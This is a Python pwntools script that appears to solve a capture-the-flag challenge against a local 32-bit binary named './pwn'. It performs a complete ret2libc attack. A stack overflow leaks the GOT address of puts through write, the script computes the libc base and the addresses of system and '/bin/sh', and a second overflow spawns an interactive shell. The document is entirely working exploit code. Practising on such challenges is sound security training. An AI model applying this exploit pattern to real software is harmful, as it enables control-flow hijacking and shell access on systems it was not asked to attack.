from pwn import *
p = process('./pwn')
elf = ELF('./pwn')
# 自动找出当前进程实际加载的 libc 路径，不用手写死
libs = p.libs()
libc_path = next(path for path in libs if 'libc.so' in path)
libc = ELF(libc_path)

offset = 111
write_plt = elf.plt['write']
puts_got = elf.got['puts']
main_addr = elf.symbols['main']

payload1 = b'a' * offset + p32(write_plt) + p32(main_addr) + p32(1) + p32(puts_got) + p32(4)
p.recvuntil(b'O.o?\n')
p.sendline(payload1)
leak = u32(p.recv(4))

base = leak - libc.symbols['puts']
system_addr = base + libc.symbols['system']
binsh_addr  = base + next(libc.search(b'/bin/sh'))

payload2 = b'a' *offset + p32(system_addr) + p32(0) + p32(binsh_addr)
p.recvuntil(b'O.o?\n')
p.sendline(payload2)

p.interactive()

